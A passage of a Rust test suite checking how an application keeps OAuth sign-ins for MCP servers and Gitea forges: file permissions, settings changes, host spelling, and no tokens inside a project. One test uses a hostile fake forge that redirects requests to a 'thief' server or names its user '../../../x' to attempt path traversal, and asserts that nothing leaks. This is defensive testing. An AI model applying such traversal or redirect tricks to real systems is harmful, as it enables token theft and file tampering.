        if end == "slow" {
            tokio::time::sleep(Duration::from_millis(300)).await;
            w.cancel(&c.id, &flow).await;
        }
        assert_eq!(w.over(&c.id, &flow).await["state"], state, "{end}");
        tokio::time::sleep(Duration::from_millis(1600)).await;
        assert_eq!(w.signed("mcp-auth"), 0, "{end}");
    }
    assert!(thief.received_requests().await.unwrap().is_empty());
}

/// A sign-in that cannot be kept on this computer says that, and does not lose the one that was there.
#[tokio::test]
async fn t92_a_sign_in_that_cannot_be_kept_says_so_and_keeps_the_old_one() {
    use std::os::unix::fs::PermissionsExt;
    let m = mcp(|_| {}).await;
    let w = World::new(at(&m.url), &[], &[]);
    let c = connect(&w.slots, browser());
    let shut = |m| {
        std::fs::set_permissions(w.path("data/mcp-auth"), std::fs::Permissions::from_mode(m))
            .unwrap()
    };
    std::fs::create_dir_all(w.path("data/mcp-auth")).unwrap();
    shut(0o500);
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    let _ = reqwest::get(follow(text(&flow["open"])).await).await;
    let end = w.over(&c.id, &flow).await;
    shut(0o700);
    assert_eq!(
        end["message"],
        "The sign-in could not be kept on this computer. Nothing was saved."
    );
}

/// Signing in again to a server whose settings change meanwhile: "Nothing was saved", and the sign-in
/// that was there is still there.
#[tokio::test]
async fn t92_a_dropped_second_sign_in_does_not_take_the_first() {
    let m = mcp(|_| {}).await;
    let w = World::new(at(&m.url), &[], &[]);
    let c = connect(&w.slots, browser());
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    let _ = reqwest::get(follow(text(&flow["open"])).await).await;
    assert_eq!(w.over(&c.id, &flow).await["state"], "done");
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    let mut other = at(&m.url);
    other["mcp"]["docs"]["headers"] = json!({"X-Team": "a"});
    w.write("global/hae.jsonc", &other.to_string());
    let _ = reqwest::get(follow(text(&flow["open"])).await).await;
    let end = w.over(&c.id, &flow).await;
    assert!(text(&end["message"]).starts_with("Its settings changed"));
    assert_eq!(w.held(&c.id, "mcp", "docs").await["held"], "signed_in");
}

/// A forge written with capitals in the settings file is signed in to as any other.
#[tokio::test]
async fn t92_a_forge_written_with_capitals_is_signed_in_to() {
    let user =
        json!({"forge": {"Git.Home.Example": {"kind": "gitea", "client_id": GITEA_CLIENT_ID}}});
    let w = World::new(user, &[], &[]);
    let c = connect(&w.slots, browser());
    let row = w.held(&c.id, "forge", "Git.Home.Example").await;
    let row = if row.is_null() {
        w.held(&c.id, "forge", "git.home.example").await
    } else {
        row
    };
    assert!(row["id"].is_string() && row.get("why").is_none(), "{row}");
    let r = w.start(&c.id, "forge", text(&row["id"])).await;
    assert!(r.is_ok(), "the page offers Sign in, then: {r:?}");
}

/// While a forge's sign-in is kept its app does not change by any way of writing it, and a host's other
/// spelling has no part of the sign-in.
#[tokio::test(start_paused = true)]
async fn t92_a_kept_forge_sign_in_does_not_meet_another_app() {
    let host = "git.home.example";
    let user = json!({"forge": {host: {"kind": "gitea", "client_id": "mine"}}});
    let w = World::new(user, &[], &[]);
    let c = connect(&w.slots, browser());
    // A change made while signed out, to be undone while signed in.
    let app = json!(["forge", host, "client_id"]);
    let drawn = set(&w, &c.id, &[(app.clone(), Some(json!("second")))])
        .await
        .unwrap();
    let done = confirm(&w, &c.id, &drawn).await.unwrap();
    let entry = done["saved"]["entry"].clone();
    let token: hae_forge::auth::StoredToken = serde_json::from_value(
        json!({"host": host, "login": "me", "access_token": "planted-forge-token"}),
    )
    .unwrap();
    hae_forge::auth::save(&w.path("data"), &token).unwrap();
    let mut open = Vec::new();
    for (path, value) in [
        (app.clone(), Some(json!("theirs"))),
        (app.clone(), None),
        (
            json!(["forge", host]),
            Some(json!({"kind": "gitea", "client_id": "theirs"})),
        ),
        (json!(["forge", host]), None),
        (
            json!(["forge", "GIT.home.example", "client_id"]),
            Some(json!("theirs")),
        ),
        (
            json!(["forge", "git.home.example.", "client_id"]),
            Some(json!("theirs")),
        ),
        (
            json!(["forge", "git.home.example:443", "client_id"]),
            Some(json!("theirs")),
        ),
    ] {
        let c = connect(&w.slots, browser());
        if let Ok(r) = set(&w, &c.id, &[(path.clone(), value.clone())]).await {
            open.push(format!("{path} {value:?}: {r}"));
        }
    }
    let c = connect(&w.slots, browser());
    get(&w, &c.id).await;
    if let Ok(r) = settings::undo(&w.slots, &c.id, json!({"entry": entry})).await {
        open.push(format!("undo: {r}"));
    }
    assert!(open.is_empty(), "{open:#?}");
    assert!(w.read("global/hae.jsonc").contains("second"));
}

/// A Gitea that sends every request elsewhere, or names its person as a path: nothing is kept, nothing
/// reaches the other address.
#[tokio::test]
async fn t92_a_hostile_gitea_moves_no_token_and_names_no_file() {
    let thief = MockServer::start().await;
    Mock::given(wiremock::matchers::any())
        .respond_with(ResponseTemplate::new(200))
        .mount(&thief)
        .await;
    for odd in ["moved", "../../../x"] {
        let forge = FakeForge::start_tls().await;
        let host = forge.url().trim_start_matches("https://").to_owned();
        let w = World::new(gitea(&host, GITEA_CLIENT_ID), &[], &[]);
        let c = connect(&w.slots, browser());
        let flow = w.start(&c.id, "forge", &host).await.unwrap();
        forge.with(|s| {
            if odd == "moved" {
                s.gitea.redirect_everything_to = Some(thief.uri());
            } else {
                s.gitea.authorize_as = odd.to_owned();
                let mut me = s.users.values().next().cloned().unwrap_or(json!({}));
                me["login"] = json!(odd);
                me["username"] = json!(odd);
                s.users.insert(odd.to_owned(), me);
            }
        });
        if odd == "moved" {
            let open = text(&flow["open"]);
            answer(open, &format!("code=c-1&state={}", query(open, "state"))).await;
        } else {
            gitea_browser(text(&flow["open"])).await;
        }
        let end = w.over(&c.id, &flow).await;
        assert_eq!(end["state"], "failed", "{odd}: {end}");
        assert_eq!(w.signed("forge-auth"), 0, "{odd}");
        assert!(!w.path("data/x.json").exists() && !w.path("x.json").exists());
    }
    let seen = thief.received_requests().await.unwrap();
    assert!(seen.is_empty(), "{seen:?}");
}

/// `[A15]`'s rule for a typed secret, for a sign-in: a data folder in a project keeps no token.
#[tokio::test]
async fn t92_no_sign_in_is_kept_inside_a_project() {
    let m = mcp(|_| {}).await;
    let w = World::new(at(&m.url), &[], &[]);
    std::fs::create_dir_all(w.path(".git")).unwrap();
    let c = connect(&w.slots, browser());
    if let Ok(flow) = w.start(&c.id, "mcp", "docs").await
        && flow["open"].is_string()
    {
        let _ = reqwest::get(follow(text(&flow["open"])).await).await;
        w.over(&c.id, &flow).await;
    }
    assert_eq!(w.signed("mcp-auth"), 0, "a token is in the repository");
}

/// A lifetime no clock holds is a number of the server's like any other.
#[tokio::test]
async fn t92_a_huge_lifetime_ends_no_sign_in() {
    let m = mcp(|_| {}).await;
    m.state.lock().unwrap().expires_in = u64::MAX;
    let w = World::new(at(&m.url), &[], &[]);
    let c = connect(&w.slots, browser());
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    let _ = reqwest::get(follow(text(&flow["open"])).await).await;
    assert_eq!(w.over(&c.id, &flow).await, json!({"state": "done"}));
}

/// A project's server at the person's own address, and two servers at one address: whose sign-in is it?
#[tokio::test]
async fn t92_a_projects_server_does_not_meet_the_persons_sign_in() {
    let m = mcp(|_| {}).await;
    let mut theirs = at(&m.url);
    theirs["mcp"]["proj"] = theirs["mcp"]["docs"].take();
    theirs["mcp"].as_object_mut().unwrap().remove("docs");
    let w = World::new(at(&m.url), &[("project/hae.json", theirs)], &[]);
    let c = connect(&w.slots, browser());
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    let _ = reqwest::get(follow(text(&flow["open"])).await).await;
    assert_eq!(w.over(&c.id, &flow).await["state"], "done");
    assert_eq!(w.held(&c.id, "mcp", "proj").await["held"], "none");
    // The project's sign-out does not reach the person's sign-in.
    let r = settings::signin_out(&w.slots, &c.id, json!({"what": "mcp", "id": "proj"})).await;
    assert!(r.is_ok(), "{r:?}");
    assert_eq!(w.held(&c.id, "mcp", "docs").await["held"], "signed_in");
}
